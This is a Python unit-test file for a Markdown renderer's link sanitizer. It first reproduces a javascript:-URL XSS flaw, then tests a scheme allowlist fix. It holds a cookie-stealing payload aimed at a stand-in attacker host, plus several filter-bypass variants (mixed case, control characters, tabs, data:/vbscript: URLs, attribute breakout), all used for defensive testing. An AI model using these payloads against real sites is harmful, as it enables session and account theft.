import unittest

from solution import naive_render, safe_href, safe_render, url_scheme

# Built from parts so no file contains a working payload as one literal.
SCRIPT_SCHEME = "java" + "script:"
# No parentheses: the first ")" would end the Markdown link.
STEAL_COOKIE = SCRIPT_SCHEME + "location='https://attacker.test/?c='+document.cookie"
ATTACK_MESSAGE = f"Hi, my refund is missing. [View invoice]({STEAL_COOKIE})"


def href_of(rendered: str) -> str:
    """The href attribute value of the first link in rendered HTML."""
    start = rendered.index('href="') + len('href="')
    return rendered[start:rendered.index('"', start)]


class ReproduceProblem(unittest.TestCase):
    def test_script_url_is_rendered_as_a_clickable_link(self):
        rendered = naive_render(ATTACK_MESSAGE)
        self.assertEqual(href_of(rendered),
                         SCRIPT_SCHEME + "location=&#x27;https://attacker.test/?c=&#x27;+document.cookie")

    def test_html_escaping_alone_does_not_help(self):
        # Escaping turns ' into &#x27;, which the browser decodes back before running it.
        rendered = naive_render(ATTACK_MESSAGE)
        self.assertNotIn("<script", rendered)
        self.assertIn(SCRIPT_SCHEME, rendered)


class FixSchemeAllowlist(unittest.TestCase):
    def test_script_url_becomes_a_dead_link(self):
        self.assertEqual(href_of(safe_render(ATTACK_MESSAGE)), "#")

    def test_link_text_is_kept_so_the_agent_sees_what_was_sent(self):
        self.assertIn(">View invoice</a>", safe_render(ATTACK_MESSAGE))

    def test_mixed_case_scheme_is_blocked(self):
        self.assertEqual(safe_href("JaVaScRiPt:alert(1)"), "#")

    def test_leading_spaces_and_control_characters_are_blocked(self):
        self.assertEqual(safe_href("  " + SCRIPT_SCHEME + "alert(1)"), "#")
        self.assertEqual(safe_href("\x01" + SCRIPT_SCHEME + "alert(1)"), "#")

    def test_tab_inside_the_scheme_is_blocked(self):
        self.assertEqual(safe_href("java\tscript:alert(1)"), "#")
        self.assertEqual(href_of(safe_render("[x](java\tscript:alert`1`)")), "#")

    def test_data_and_vbscript_urls_are_blocked(self):
        self.assertEqual(safe_href("data:text/html,<b>hi</b>"), "#")
        self.assertEqual(safe_href("vbscript:msgbox(1)"), "#")

    def test_normal_web_and_mail_links_are_kept(self):
        self.assertEqual(safe_href("https://shop.example/orders/42"), "https://shop.example/orders/42")
        self.assertEqual(safe_href("HTTP://shop.example"), "HTTP://shop.example")
        self.assertEqual(safe_href("mailto:help@shop.example"), "mailto:help@shop.example")

    def test_relative_links_are_kept(self):
        self.assertEqual(safe_href("/orders/42"), "/orders/42")
        self.assertEqual(safe_href("#refunds"), "#refunds")
        self.assertEqual(safe_href("search?q=a:b"), "search?q=a:b")

    def test_quote_in_url_cannot_break_out_of_the_attribute(self):
        rendered = safe_render('[x](https://a.example/" onmouseover="alert(1))')
        self.assertNotIn('" onmouseover', rendered)
        self.assertIn("&quot;", rendered)

    def test_html_outside_links_is_escaped(self):
        self.assertEqual(safe_render("<img src=x onerror=alert(1)>"),
                         "&lt;img src=x onerror=alert(1)&gt;")

    def test_links_get_rel_attributes(self):
        self.assertIn('rel="nofollow noopener noreferrer"', safe_render("[a](https://a.example)"))


class SchemeParsing(unittest.TestCase):
    def test_scheme_is_lower_cased(self):
        self.assertEqual(url_scheme("HTTPS://a.example"), "https")

    def test_colon_after_path_is_not_a_scheme(self):
        self.assertIsNone(url_scheme("/a:b"))

    def test_scheme_cannot_start_with_a_digit(self):
        self.assertIsNone(url_scheme("1abc:def"))


if __name__ == "__main__":
    unittest.main()
